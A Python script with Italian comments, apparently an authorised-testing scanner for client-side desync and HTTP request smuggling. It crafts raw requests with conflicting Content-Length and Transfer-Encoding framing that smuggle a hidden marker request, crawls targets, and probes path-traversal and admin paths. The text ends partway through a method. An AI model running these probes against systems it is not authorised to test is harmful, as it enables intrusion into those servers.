#!/usr/bin/env python3
"""
Client-Side Desynchronization (CSD) Vulnerability Detection Script — v3
=========================================================================

Rilevamento di vulnerabilità di Client-Side Desync (CSD) secondo la
metodologia pubblicata da PortSwigger:
  - https://portswigger.net/web-security/request-smuggling/browser/client-side-desync
  - https://portswigger.net/research/browser-powered-desync-attacks

Ogni endpoint viene testato con più "varianti" di framing ambiguo della
richiesta (vedi DESYNC_VARIANTS più sotto): Content-Length dichiarato più
corto del reale, Transfer-Encoding con coda extra dopo il chunk
terminatore, Transfer-Encoding offuscato/duplicato (per vedere se un
parser lo ignora cadendo su un body di lunghezza 0), e Content-Length +
Transfer-Encoding dichiarati insieme (violazione RFC 7230 che front-end e
back-end possono interpretare in modo diverso). Nota: solo la variante
"cl_short" è realisticamente innescabile da un vero browser via fetch/XHR,
perché le altre richiedono header (Transfer-Encoding, Content-Length)
che un browser non permette a JavaScript di impostare direttamente: le
altre varianti servono a individuare punti di ambiguità nel parsing HTTP
della catena front-end/back-end, propedeutici a un CSD reale.

SOLO per test di bug bounty / pentest autorizzati sui propri target.


"""

from __future__ import annotations

import argparse
import json
import logging
import random
import re
import socket
import ssl
import string
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import asdict, dataclass
from typing import Callable
from datetime import datetime, timezone
from html.parser import HTMLParser
from urllib.parse import urljoin, urlparse

logger = logging.getLogger("desync-detector")

DEFAULT_STATIC_ENDPOINTS = [
    "/favicon.ico",
    "/robots.txt",
    "/sitemap.xml",
    "/css/style.css",
    "/js/app.js",
    "/images/logo.png",
    "/assets/main.css",
    "/static/bundle.js",
]

DEFAULT_REDIRECT_CANDIDATES = [
    "/admin",
    "/login",
    "/wp-admin",
    "/administrator",
    "/dashboard",
    "/panel",
    "/secure",
    "/private",
]

DEFAULT_TRAVERSAL_PAYLOADS = [
    "/%2e%2e%2f",
    "/%2e%2e%2f%2e%2e%2f",
    "/%2e%2e%2f%2e%2e%2f%2e%2e%2f",
]

USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
)


# --------------------------------------------------------------------------- #
# Dati
# --------------------------------------------------------------------------- #

@dataclass
class ProbeResult:
    endpoint: str
    vulnerable: bool = False
    potential: bool = False
    response_time: float | None = None
    status1: int | None = None
    status2: int | None = None
    test_id: str | None = None
    details: str | None = None
    reason: str | None = None
    confidence: float | None = None
    variant: str | None = None
    # True quando l'esito non è un vero "non vulnerabile" ma un timeout/errore
    # di rete durante il probe: va escluso dal calcolo della confidenza nelle
    # conferme ripetute, altrimenti il rumore di rete abbassa la confidenza
    # tanto quanto un vero esito negativo.
    inconclusive: bool = False
    # Esito del controllo di ri-sincronizzazione della coda dopo un leak
    # confermato: True se una seconda richiesta di follow-up torna "in pari"
    # (prova che si è trattato di uno slittamento di una posizione nella
    # coda e non di un errore casuale), None se non è stato possibile
    # verificarlo (es. per timeout).
    queue_resynced: bool | None = None


@dataclass
class HTTPResponse:
    status_code: int
    status_line: str
    headers: dict[str, str]
    body: bytes


def join_path(base_path: str, endpoint: str) -> str:
    """Unisce l'eventuale percorso base dell'URL target con un endpoint."""
    if not endpoint.startswith("/"):
        endpoint = "/" + endpoint
    return f"{base_path}{endpoint}" if base_path else endpoint


def random_id(length: int = 12) -> str:
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=length))


# --------------------------------------------------------------------------- #
# Client HTTP raw: unico modo per controllare davvero Content-Length e body
# --------------------------------------------------------------------------- #

class RawHTTPClient:
    """Client HTTP/1.1 minimale su socket raw.

    Necessario perché le librerie ad alto livello (requests, http.client, ...)
    ricalcolano sempre Content-Length/Transfer-Encoding in base al body che
    gli passi: non permettono di dichiarare una lunghezza diversa da quella
    effettivamente trasmessa, che è esattamente ciò che serve per testare un
    desync.
    """

    def __init__(self, host: str, port: int, use_tls: bool, timeout: float = 10.0,
                 verify_tls: bool = True, sni_host: str | None = None):
        self.host = host
        self.port = port
        self.use_tls = use_tls
        self.timeout = timeout
        self.verify_tls = verify_tls
        self.sni_host = sni_host or host
        self.sock: socket.socket | ssl.SSLSocket | None = None
        # Buffer persistente tra una read_response() e la successiva sulla
        # stessa connessione: un singolo recv() può contenere più di una
        # risposta (tipico su connessioni locali/veloci o quando il server
        # risponde subito a richieste pipelined). Senza questo buffer, i
        # byte della risposta successiva già arrivati verrebbero scartati
        # alla fine della read_response() corrente, producendo falsi
        # negativi proprio nei casi di desync che lo script deve rilevare.
        self._buf = b""

    def connect(self) -> None:
        raw_sock = socket.create_connection((self.host, self.port), timeout=self.timeout)
        if self.use_tls:
            ctx = ssl.create_default_context()
            if not self.verify_tls:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            self.sock = ctx.wrap_socket(raw_sock, server_hostname=self.sni_host)
        else:
            self.sock = raw_sock
        self.sock.settimeout(self.timeout)
        self._buf = b""

    def close(self) -> None:
        if self.sock is not None:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None

    def send_raw(self, data: bytes) -> None:
        if self.sock is None:
            self.connect()
        self.sock.sendall(data)

    def _recv_chunk(self, size: int = 4096) -> bytes:
        try:
            return self.sock.recv(size)
        except socket.timeout:
            return b""

    def _read_until(self, marker: bytes) -> bytes | None:
        """Legge dal buffer interno (riempiendolo dal socket se necessario)
        finché `marker` non compare, poi ritorna tutto ciò che lo precede e
        lascia il resto (incluso ciò che segue il marker) nel buffer interno
        per la prossima chiamata — su questa o sulla prossima read_response().
        Ritorna None se la connessione si chiude prima che il marker compaia."""
        while marker not in self._buf:
            chunk = self._recv_chunk()
            if not chunk:
                return None
            self._buf += chunk
        head, _, rest = self._buf.partition(marker)
        self._buf = rest
        return head

    def _read_exact(self, n: int) -> bytes:
        """Legge esattamente `n` byte (o meno, se la connessione si chiude
        prima), lasciando l'eventuale eccedenza nel buffer interno."""
        while len(self._buf) < n:
            chunk = self._recv_chunk()
            if not chunk:
                break
            self._buf += chunk
        data, self._buf = self._buf[:n], self._buf[n:]
        return data

    def _read_until_close(self) -> bytes:
        """Legge finché il server non chiude la connessione: usato per i
        body delimitati dalla chiusura (nessun Content-Length/Transfer-
        Encoding, 'Connection: close' dichiarato)."""
        body = self._buf
        self._buf = b""
        while True:
            chunk = self._recv_chunk()
            if not chunk:
                return body
            body += chunk

    def read_response(self) -> HTTPResponse:
        """Legge una singola risposta HTTP, rispettando Content-Length /
        Transfer-Encoding: chunked, così da fermarsi esattamente dove finisce
        la risposta. Gestisce anche: risposte 1xx informazionali intermedie
        (scartate, si continua sulla stessa connessione), body delimitato
        dalla chiusura della connessione quando non c'è CL né TE, e segnala
        (via log) quando CL e TE compaiono insieme nella risposta — framing
        ambiguo anche lato risposta, non solo lato richiesta. Parser
        volutamente minimale: non valida ogni caso limite della RFC, ma è
        sufficiente per i server tipicamente incontrati in un test. Il
        buffer interno è persistente tra chiamate: eventuali byte di una
        risposta successiva già arrivati nello stesso recv() non vengono
        scartati."""
        while True:
            head = self._read_until(b"\r\n\r\n")
            if head is None:
                raise ConnectionError("connessione chiusa prima della fine degli header")

            lines = head.split(b"\r\n")
            status_line = lines[0].decode("latin1", "replace")
            headers: dict[str, str] = {}
            for line in lines[1:]:
                if b":" in line:
                    k, _, v = line.partition(b":")
                    headers[k.strip().decode("latin1").lower()] = v.strip().decode("latin1")

            try:
                status_code = int(status_line.split(" ")[1])
            except (IndexError, ValueError):
                status_code = 0

            if 100 <= status_code < 200 and status_code != 101:
                # Risposta provvisoria (es. 100 Continue, 103 Early Hints):
                # non ha body, si continua a leggere la risposta finale
                # vera e propria sulla stessa connessione. 101 (Switching
                # Protocols) è escluso perché cambia protocollo e non va
                # trattato come "scartabile".
                logger.debug("risposta provvisoria %s ricevuta, continuo a leggere", status_code)
                continue
            break

        content_length = headers.get("content-length")
        transfer_encoding = headers.get("transfer-encoding", "")
        chunked = "chunked" in transfer_encoding.lower()

        if chunked and content_length is not None:
            logger.debug(
                "risposta (status %s) con Content-Length e Transfer-Encoding "
                "insieme: framing ambiguo anche lato risposta, priorità a "
                "chunked per RFC 7230 §3.3.3", status_code,
            )

        if chunked:
            body = self._read_chunked()
        elif content_length is not None and content_length.strip().isdigit():
            body = self._read_exact(int(content_length))
        elif headers.get("connection", "").lower() == "close":
            body = self._read_until_close()
        else:
            # Nessun Content-Length né Transfer-Encoding, e la connessione
            # non è dichiarata "close": non c'è un modo affidabile di sapere
            # dove finisce il body senza rischiare di bloccarsi in attesa di
            # byte che non arriveranno mai. Si assume body vuoto (il caso
            # comune per 204/304 e molte risposte minimali) — un'ambiguità
            # di per sé degna di nota, ma non trattata come fatale.
            body = b""

        return HTTPResponse(status_code, status_line, headers, body)

    def _read_chunked(self) -> bytes:
        body = b""
        while True:
            size_line = self._read_until(b"\r\n")
            if size_line is None:
                return body
            try:
                size = int(size_line.split(b";")[0], 16)
            except ValueError:
                return body
            if size == 0:
                # Consuma gli eventuali trailer, riga per riga, fino alla
                # riga vuota che chiude il body chunked (RFC 7230 §4.1.2).
                while True:
                    trailer_line = self._read_until(b"\r\n")
                    if trailer_line is None or trailer_line == b"":
                        break
                return body
            body += self._read_exact(size)
            self._read_exact(2)  # CRLF finale del chunk


def build_simple_get(path: str, host: str) -> bytes:
    return (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {USER_AGENT}\r\n"
        f"Connection: keep-alive\r\n\r\n"
    ).encode()


def _hidden_request(host: str, test_id: str) -> bytes:
    """La richiesta 'nascosta' che, se il desync avviene, viene letta dal
    server come richiesta successiva sulla stessa connessione invece che
    come parte del body della richiesta precedente."""
    return (
        f"GET /404-csd-{test_id} HTTP/1.1\r\n"
        f"Host: {host}\r\nFoo: bar\r\n\r\n"
    ).encode()


def _chunked_body(data: bytes) -> bytes:
    return f"{len(data):x}\r\n".encode() + data + b"\r\n0\r\n\r\n"


# --------------------------------------------------------------------------- #
# Varianti di framing ambiguo (CL short, TE con coda extra, TE offuscato/
# duplicato, CL+TE insieme). Ogni builder riceve (path, host, test_id) e
# ritorna i byte grezzi della richiesta, con la "hidden request" incorporata
# in un punto che, in caso di desync, finisce interpretata come richiesta
# successiva sulla stessa connessione keep-alive.
# --------------------------------------------------------------------------- #

def build_variant_cl_short(path: str, host: str, test_id: str) -> bytes:
    """CL.0 classico: Content-Length dichiara solo `visible_body`, ma sul
    filo viene inviata anche la hidden request subito dopo."""
    visible_body = b"test=1"
    headers = {
        "Host": host,
        "User-Agent": USER_AGENT,
        "Content-Type": "application/x-www-form-urlencoded",
        "Content-Length": str(len(visible_body)),
        "Connection": "keep-alive",
    }
    header_block = "".join(f"{k}: {v}\r\n" for k, v in headers.items())
    request_line = f"POST {path} HTTP/1.1\r\n"
    return (request_line.encode() + header_block.encode() + b"\r\n"
            + visible_body + _hidden_request(host, test_id))


def build_variant_te_extra_after_terminator(path: str, host: str, test_id: str) -> bytes:
    """TE chunked correttamente formato, ma con byte extra (la hidden
    request) subito dopo il chunk terminatore '0\\r\\n\\r\\n'. Su un server
    che non delimita rigorosamente la fine del body chunked, quei byte
    possono finire mescolati alla richiesta successiva invece di essere
    scartati o bufferizzati come nuova richiesta pulita."""
    chunked_body = _chunked_body(b"test=1")
    headers = {
        "Host": host,
        "User-Agent": USER_AGENT,
        "Content-Type": "application/x-www-form-urlencoded",
        "Transfer-Encoding": "chunked",
        "Connection": "keep-alive",
    }
    header_block = "".join(f"{k}: {v}\r\n" for k, v in headers.items())
    request_line = f"POST {path} HTTP/1.1\r\n"
    return (request_line.encode() + header_block.encode() + b"\r\n"
            + chunked_body + _hidden_request(host, test_id))


def build_variant_te_space_before_colon(path: str, host: str, test_id: str) -> bytes:
    """Transfer-Encoding con uno spazio prima dei due punti ('Transfer-Encoding :
    chunked'): header non valido per RFC 7230, che alcuni parser ignorano
    del tutto. Se il server che riceve la richiesta non riconosce questo
    header come un vero Transfer-Encoding e non c'è Content-Length, deve
    considerare il body di lunghezza zero: i byte della hidden request
    inviati subito dopo gli header diventano allora la richiesta
    successiva sulla connessione."""
    header_lines = (
        f"Host: {host}\r\n"
        f"User-Agent: {USER_AGENT}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Transfer-Encoding : chunked\r\n"
        f"Connection: keep-alive\r\n"
    )
    request_line = f"POST {path} HTTP/1.1\r\n"
    return request_line.encode() + header_lines.encode() + b"\r\n" + _hidden_request(host, test_id)


def build_variant_te_duplicate(path: str, host: str, test_id: str) -> bytes:
    """Due header Transfer-Encoding (chunked, poi identity): RFC 7230
    impone di rifiutare la richiesta; se invece viene accettata usando
    l'ultimo valore ('identity'), il server tratta il body come assente e
    i byte della hidden request diventano la richiesta successiva."""
    header_lines = (
        f"Host: {host}\r\n"
        f"User-Agent: {USER_AGENT}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Transfer-Encoding: identity\r\n"
        f"Connection: keep-alive\r\n"
    )
    request_line = f"POST {path} HTTP/1.1\r\n"
    return request_line.encode() + header_lines.encode() + b"\r\n" + _hidden_request(host, test_id)


def build_variant_cl_te_both(path: str, host: str, test_id: str) -> bytes:
    """Content-Length e Transfer-Encoding dichiarati insieme nella stessa
    richiesta: per RFC 7230 §3.3.3 va rifiutata (ambiguità tra front-end e
    back-end su quale dei due usare per delimitare il body). Qui il body è
    comunque un chunked valido seguito dalla hidden request: se un layer
    della catena usa il Content-Length (che copre solo il primo chunk) e
    un altro usa il framing chunked, il punto in cui finisce la richiesta
    diventa ambiguo."""
    chunk_data = b"test=1"
    chunked_body = _chunked_body(chunk_data)
    header_lines = (
        f"Host: {host}\r\n"
        f"User-Agent: {USER_AGENT}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(chunk_data)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Connection: keep-alive\r\n"
    )
    request_line = f"POST {path} HTTP/1.1\r\n"
    return (request_line.encode() + header_lines.encode() + b"\r\n"
            + chunked_body + _hidden_request(host, test_id))


@dataclass
class DesyncVariant:
    name: str
    description: str
    builder: "Callable[[str, str, str], bytes]"
    # True solo se la variante è realisticamente innescabile da un browser
    # reale (fetch/XHR) senza dover impostare header "forbidden".
    browser_exploitable: bool = False
    # True se, indipendentemente dal leak della hidden request, anche il
    # solo status della prima risposta (non un errore 4xx di rifiuto) è
    # già un indicatore di ambiguità RFC da segnalare.
    flag_non_rejection: bool = False


DESYNC_VARIANTS: list[DesyncVariant] = [
    DesyncVariant(
        "cl_short",
        "Content-Length dichiarato più corto del body reale (CL.0)",
        build_variant_cl_short,
        browser_exploitable=True,
    ),
    DesyncVariant(
        "te_extra_after_terminator",
        "Transfer-Encoding chunked con byte extra dopo il terminatore",
        build_variant_te_extra_after_terminator,
    ),
    DesyncVariant(
        "te_space_before_colon",
        "Transfer-Encoding offuscato (spazio prima dei due punti)",
        build_variant_te_space_before_colon,
    ),
    DesyncVariant(
        "te_duplicate",
        "Due header Transfer-Encoding (chunked + identity)",
        build_variant_te_duplicate,
    ),
    DesyncVariant(
        "cl_te_both",
        "Content-Length e Transfer-Encoding dichiarati insieme",
        build_variant_cl_te_both,
        flag_non_rejection=True,
    ),
]

VARIANTS_BY_NAME: dict[str, DesyncVariant] = {v.name: v for v in DESYNC_VARIANTS}


# --------------------------------------------------------------------------- #
# Crawler leggero per scoprire endpoint reali (nessuna dipendenza esterna)
# --------------------------------------------------------------------------- #

class _LinkExtractor(HTMLParser):
    """Estrae gli attributi che puntano ad altre risorse da una pagina HTML,
    usando solo html.parser di libreria standard (niente BeautifulSoup, per
    restare senza dipendenze esterne)."""

    _LINK_ATTRS = {
        "a": "href",
        "link": "href",
        "script": "src",
        "img": "src",
        "form": "action",
        "iframe": "src",
    }

    def __init__(self) -> None:
        super().__init__()
        self.links: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        attr_name = self._LINK_ATTRS.get(tag)
        if not attr_name:
            return
        for name, value in attrs:
            if name == attr_name and value:
                self.links.append(value)
                break


def extract_links(html: str) -> list[str]:
    parser = _LinkExtractor()
    try:
        parser.feed(html)
    except Exception:
        pass
    return parser.links


class SiteCrawler:
    """Crawl same-origin minimale più parsing di robots.txt/sitemap.xml, per
    scoprire endpoint realmente esistenti invece di affidarsi solo a liste di
    path indovinati. Usa RawHTTPClient (stesso client del resto dello
    script), quindi nessuna dipendenza esterna in più."""

    def __init__(self, host: str, port: int, use_tls: bool, base_path: str,
                 timeout: float = 10.0, verify_tls: bool = True,
                 max_depth: int = 2, max_pages: int = 50):
        self.host = host
        self.port = port
        self.use_tls = use_tls
        self.base_path = base_path
        self.timeout = timeout
        self.verify_tls = verify_tls
        self.max_depth = max_depth
        self.max_pages = max_pages
        self.origin = f"{'https' if use_tls else 'http'}://{host}"

    def _fetch(self, path: str) -> HTTPResponse | None:
        client = RawHTTPClient(self.host, self.port, self.use_tls,
                                timeout=self.timeout, verify_tls=self.verify_tls)
        try:
            client.connect()
            client.send_raw(build_simple_get(path, self.host))
            return client.read_response()
        except Exception as exc:
            logger.debug("crawl: errore su %s: %s", path, exc)
            return None
        finally:
            client.close()

    def _strip_base(self, path: str) -> str:
        """Riporta un path assoluto alla forma 'relativa al base_path' usata
        altrove nello script (es. join_path la riaggiunge dopo)."""
        if self.base_path and path.startswith(self.base_path):
            return path[len(self.base_path):] or "/"
        return path

    def _same_origin_path(self, link: str, current_path: str) -> str | None:
        if link.startswith(("mailto:", "tel:", "javascript:", "#", "data:")):
            return None
        absolute = urljoin(f"{self.origin}{current_path}", link)
        parsed = urlparse(absolute)
        if parsed.hostname and parsed.hostname != self.host:
            return None  # fuori dal dominio target, non lo seguiamo
        path = parsed.path or "/"
        if parsed.query:
            path += f"?{parsed.query}"
        return path

    def discover_robots_and_sitemap(self) -> tuple[list[str], list[str]]:
        """Ritorna (candidati da robots.txt Disallow, url da sitemap.xml),
        entrambi relativi al base_path."""
        disallowed: list[str] = []
        sitemap_paths = ["/sitemap.xml"]

        robots = self._fetch(join_path(self.base_path, "/robots.txt"))
        if robots and robots.status_code == 200:
            text = robots.body.decode("utf-8", "replace")
            explicit_sitemaps = []
            for line in text.splitlines():
                line = line.strip()
                if line.lower().startswith("disallow:"):
                    value = line.split(":", 1)[1].strip()
                    if value and value != "/":
                        disallowed.append(self._strip_base(value))
                elif line.lower().startswith("sitemap:"):
                    parsed = urlparse(line.split(":", 1)[1].strip())
                    if parsed.hostname in (None, self.host):
                        explicit_sitemaps.append(parsed.path or "/sitemap.xml")
            if explicit_sitemaps:
                sitemap_paths = explicit_sitemaps

        sitemap_entries: list[str] = []
        for sm_path in sitemap_paths:
            sm = self._fetch(join_path(self.base_path, sm_path))
            if sm and sm.status_code == 200:
                for loc in re.findall(rb"<loc>(.*?)</loc>", sm.body, re.IGNORECASE):
                    parsed = urlparse(loc.decode("utf-8", "replace"))
                    if parsed.hostname in (None, self.host):
                        sitemap_entries.append(self._strip_base(parsed.path or "/"))

        return disallowed, sitemap_entries

    def crawl_links(self) -> list[str]:
        """BFS same-origin a partire dalla home page, fino a
        max_depth/max_pages. Ritorna path relativi al base_path."""
        start_path = self.base_path or "/"
        visited: set[str] = set()
        queue: list[tuple[str, int]] = [(start_path, 0)]
        discovered: list[str] = []

        while queue and len(visited) < self.max_pages:
            path, depth = queue.pop(0)
            if path in visited:
                continue
            visited.add(path)

            response = self._fetch(path)
            if response is None or response.status_code >= 400:
                continue
            discovered.append(self._strip_base(path))

            if depth >= self.max_depth:
                continue

            content_type = response.headers.get("content-type", "")
            if "html" not in content_type:
                continue

            html = response.body.decode("utf-8", "replace")
            for link in extract_links(html):
                resolved = self._same_origin_path(link, path)
                if resolved and resolved not in visited:
                    queue.append((resolved, depth + 1))

        return discovered


# --------------------------------------------------------------------------- #
# Probe CSD
# --------------------------------------------------------------------------- #

class DesyncProbe:
    def __init__(self, host: str, port: int, use_tls: bool, base_path: str,
                 timeout: float = 10.0, verify_tls: bool = True):
        self.host = host
        self.port = port
        self.use_tls = use_tls
        self.base_path = base_path
        self.timeout = timeout
        self.verify_tls = verify_tls

    def full_path(self, endpoint: str) -> str:
        return join_path(self.base_path, endpoint)

    def _client(self) -> RawHTTPClient:
        return RawHTTPClient(self.host, self.port, self.use_tls,
                              timeout=self.timeout, verify_tls=self.verify_tls)

    def probe_variant(self, endpoint: str, variant: DesyncVariant) -> ProbeResult:
        """Invia una richiesta costruita secondo `variant` (un particolare
        framing ambiguo: vedi DESYNC_VARIANTS), che incorpora una richiesta
        GET "nascosta" con un identificativo univoco, poi una richiesta di
        follow-up sulla stessa connessione: se la risposta che arriva per
        prima è quella della richiesta nascosta invece che quella del
        follow-up, è il segnale di desync."""
        path = self.full_path(endpoint)
        test_id = random_id(12)
        tag = f"[{variant.name}]"

        client = self._client()
        try:
            client.connect()
            request = variant.builder(path, self.host, test_id)
            start = time.monotonic()
            client.send_raw(request)
            try:
                response1 = client.read_response()
            except (socket.timeout, ConnectionError, OSError) as exc:
                return ProbeResult(
                    endpoint, variant=variant.name, inconclusive=True,
                    reason=f"{tag} timeout/errore di rete ({exc}) - esito "
                    "inconcludente, non un vero negativo",
                )
            elapsed = time.monotonic() - start

            non_rejection_note = ""
            if variant.flag_non_rejection and response1.status_code not in (400, 413, 501):
                non_rejection_note = (
                    " — il server ha accettato Content-Length e Transfer-Encoding "
                    "insieme (violazione RFC 7230 §3.3.3): front-end e back-end "
                    "potrebbero disaccordare su quale usare per delimitare il body"
                )

            if elapsed >= 2.0:
                return ProbeResult(
                    endpoint, variant=variant.name, response_time=elapsed,
                    status1=response1.status_code,
                    reason=f"{tag} il server ha impiegato {elapsed:.2f}s - "
                    f"non vulnerabile{non_rejection_note}",
                )

            time.sleep(0.5)
            try:
                client.send_raw(build_simple_get(path, self.host))
                response2 = client.read_response()
            except (socket.timeout, ConnectionError, OSError):
                return ProbeResult(
                    endpoint, variant=variant.name, potential=True, inconclusive=True,
                    response_time=elapsed, status1=response1.status_code,
                    reason=f"{tag} la richiesta di follow-up è andata in timeout - "
                    f"desync possibile ma non confermato (esito inconcludente, "
                    f"non un vero negativo){non_rejection_note}",
                )

            body_text = response2.body.decode("latin1", "replace")
            headers_text = " ".join(f"{k}: {v}" for k, v in response2.headers.items())
            if response2.status_code == 404 and (test_id in body_text or test_id in headers_text):
                queue_resynced = self._check_queue_resync(client, path)
                resync_note = {
                    True: " — confermato anche da una terza richiesta tornata in pari "
                          "(prova che si tratta di uno slittamento di una posizione nella "
                          "coda, non di un errore casuale)",
                    False: " — ATTENZIONE: anche una terza richiesta è risultata fuori "
                           "sincrono: possibile coda più profonda o comportamento diverso "
                           "dal semplice CSD, verificare manualmente",
                    None: " (non è stato possibile verificare la ri-sincronizzazione "
                          "della coda per timeout/errore di rete)",
                }[queue_resynced]
                return ProbeResult(
                    endpoint, vulnerable=True, variant=variant.name, response_time=elapsed,
                    status1=response1.status_code, status2=response2.status_code,
                    test_id=test_id, queue_resynced=queue_resynced,
                    details=f"{tag} la richiesta nascosta ({test_id}) ha ricevuto "
                    f"risposta 404 sulla connessione riutilizzata, al posto del "
                    f"follow-up{non_rejection_note}{resync_note}",
                )
            return ProbeResult(
                endpoint, variant=variant.name, potential=bool(non_rejection_note),
                response_time=elapsed,
                status1=response1.status_code, status2=response2.status_code,
                reason=f"{tag} risposta rapida ma nessun desync confermato{non_rejection_note}",
            )
        finally:
            client.close()

    def _check_queue_resync(self, client: RawHTTPClient, path: str) -> bool | None:
        """Dopo aver osservato il leak (la hidden request ha "rubato" la
        risposta del follow-up), invia UNA richiesta in più sulla stessa
        connessione e verifica che torni la risposta attesa per `path`
        (non più un 404 con contenuti della hidden request). Se la coda
        torna in pari dopo esattamente uno slittamento, è una prova più
        solida che il leak era davvero uno slittamento di una posizione
        nella coda delle risposte (il meccanismo di un vero CSD) e non una
        coincidenza o un errore del server scorrelato. Non prova ancora un
        impatto su una vittima reale: per quello serve un test mirato (es.
        cache poisoning) con un'altra connessione/vittima."""
        try:
            client.send_raw(build_simple_get(path, self.host))
            response3 = client.read_response()
        except (socket.timeout, ConnectionError, OSError):
            return None
        body_text = response3.body.decode("latin1", "replace")
        looks_like_stale_hidden = response3.status_code == 404 and "404-csd-" in body_text
        return not looks_like_stale_hidden

    def probe(self, endpoint: str, variants: list[DesyncVariant] | None = None) -> list[ProbeResult]:
        """Esegue tutte le varianti di desync (o il sottoinsieme passato) su
        un endpoint e ritorna un risultato per ciascuna."""
        return [self.probe_variant(endpoint, v) for v in (variants or DESYNC_VARIANTS)]


# --------------------------------------------------------------------------- #
# Scanner
# --------------------------------------------------------------------------- #

class DesyncScanner:
    def __init__(self, target_url: str, timeout: float = 10.0, concurrency: int = 5,
                 verify_tls: bool = True, confirmations: int = 5,
                 confidence_threshold: float = 60.0, delay: float = 0.0,
                 enable_crawl: bool = False, crawl_depth: int = 2, max_crawl_pages: int = 50):
        parsed = urlparse(target_url)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            raise ValueError("URL non valido: serve http:// o https://host[:porta][/percorso]")

        self.target_url = target_url.rstrip("/")
        self.host = parsed.hostname
        self.port = parsed.port or (443 if parsed.scheme == "https" else 80)
        self.use_tls = parsed.scheme == "https"
        self.base_path = parsed.path.rstrip("/")
        self.timeout = timeout
        self.concurrency = concurrency
        self.verify_tls = verify_tls
        self.confirmations = confirmations
        self.confidence_threshold = confidence_threshold
        self.delay = delay
        self.enable_crawl = enable_crawl
        self.crawl_depth = crawl_depth
        self.max_crawl_pages = max_crawl_pages
        self.probe = DesyncProbe(self.host, self.port, self.use_tls, self.base_path,
                                  timeout=timeout, verify_tls=verify_tls)

    # -- scoperta endpoint reali --------------------------------------------- #

    def crawl_target(self) -> tuple[list[str], list[str]]:
        """Esegue crawl + robots.txt/sitemap.xml. Ritorna
        (endpoint_pubblici, candidati_nascosti): i primi arricchiscono gli
        endpoint "statici" (pagine reali, confermate), i secondi i candidati
        di redirect (path da robots.txt, tipicamente non linkati)."""
        logger.info("Scoperta endpoint reali (crawl + robots.txt + sitemap.xml)...")
        crawler = SiteCrawler(self.host, self.port, self.use_tls, self.base_path,
                               timeout=self.timeout, verify_tls=self.verify_tls,
                               max_depth=self.crawl_depth, max_pages=self.max_crawl_pages)
        disallowed, sitemap_entries = crawler.discover_robots_and_sitemap()
        linked = crawler.crawl_links()

        public_endpoints = sorted(set(linked) | set(sitemap_entries))
        hidden_candidates = sorted(set(disallowed))
        logger.info("Crawl: %d endpoint pubblici, %d candidati da robots.txt",
                    len(public_endpoints), len(hidden_candidates))
        return public_endpoints, hidden_candidates

    # -- connettività ------------------------------------------------------ #

    def test_basic_connectivity(self) -> bool:
        logger.info("Verifica connettività verso %s", self.target_url)
        client = RawHTTPClient(self.host, self.port, self.use_tls,
                                timeout=self.timeout, verify_tls=self.verify_tls)
        try:
            client.connect()
            client.send_raw(build_simple_get(self.base_path or "/", self.host))
            response = client.read_response()
            logger.info("Target raggiungibile (status %s)", response.status_code)
            return True
        except Exception as exc:
            logger.error("Impossibile raggiungere il target: %s", exc)
            return False
        finally:
            client.close()

    # -- fasi di test -------------------------------------------------------- #

    def _run_probes(self, endpoints: list[str]) -> tuple[list[ProbeResult], list[ProbeResult]]:
        vulnerable: list[ProbeResult] = []
        potential: list[ProbeResult] = []
        with ThreadPoolExecutor(max_workers=self.concurrency) as pool:
            futures = {pool.submit(self.probe.probe, ep): ep for ep in endpoints}
            for future in as_completed(futures):
                results = future.result()  # una ProbeResult per variante testata
                for result in results:
                    if result.vulnerable:
                        vulnerable.append(result)
                        logger.warning("[VULNERABILE] %s - %s", result.endpoint, result.details)
                    elif result.potential:
                        potential.append(result)
                        logger.info("[POTENZIALE] %s - %s", result.endpoint, result.reason)
                    else:
                        logger.debug("[OK] %s - %s", result.endpoint, result.reason)
                if self.delay:
                    time.sleep(self.delay)
        return vulnerable, potential

    def test_static_file_endpoints(self, endpoints: list[str]) -> tuple[list[ProbeResult], list[ProbeResult]]:
        logger.info("Test su endpoint statici...")
        return self._run_probes(endpoints)

    def test_redirect_endpoints(self, candidates: list[str]) -> tuple[list[ProbeResult], list[ProbeResult]]:
        logger.info("Test su endpoint che generano redirect...")
        redirecting = []
        for endpoint in candidates:
            client = RawHTTPClient(self.host, self.port, self.use_tls,
                                    timeout=self.timeout, verify_tls=self.verify_tls)
            try:
                client.connect()
                client.send_raw(build_simple_get(self.probe.full_path(endpoint), self.host))
                response = client.read_response()
                if response.status_code in (301, 302, 303, 307, 308):
                    logger.info("%s genera redirect (%s) - lo includo nel test CSD",
                                endpoint, response.status_code)
                    redirecting.append(endpoint)
            except Exception as exc:
                logger.debug("Errore testando %s: %s", endpoint, exc)
            finally:
                client.close()
        if not redirecting:
            return [], []
        return self._run_probes(redirecting)

    def test_error_triggering_payloads(self, payloads: list[str]) -> list[ProbeResult]:
        logger.info("Test su payload che innescano errori (path traversal, ...)")
        vulnerable, _potential = self._run_probes(payloads)
        return vulnerable

    def confirm(self, result: ProbeResult) -> ProbeResult:
        """Ripete solo la variante che ha segnalato la vulnerabilità (non
        tutte le varianti), per non sprecare richieste su quelle già
        risultate non vulnerabili su questo endpoint.

        La confidenza è calcolata solo sui tentativi "conclusivi": un
        timeout o un errore di rete durante il probe (campo
        `inconclusive`) non è un vero esito negativo, quindi va escluso dal
        denominatore. Altrimenti il rumore di rete abbasserebbe la
        confidenza allo stesso modo di un vero "non vulnerabile", rendendo
        la soglia --confidence-threshold inaffidabile su target lenti o
        instabili."""
        logger.info("Conferma vulnerabilità per %s (variante: %s)...", result.endpoint, result.variant)
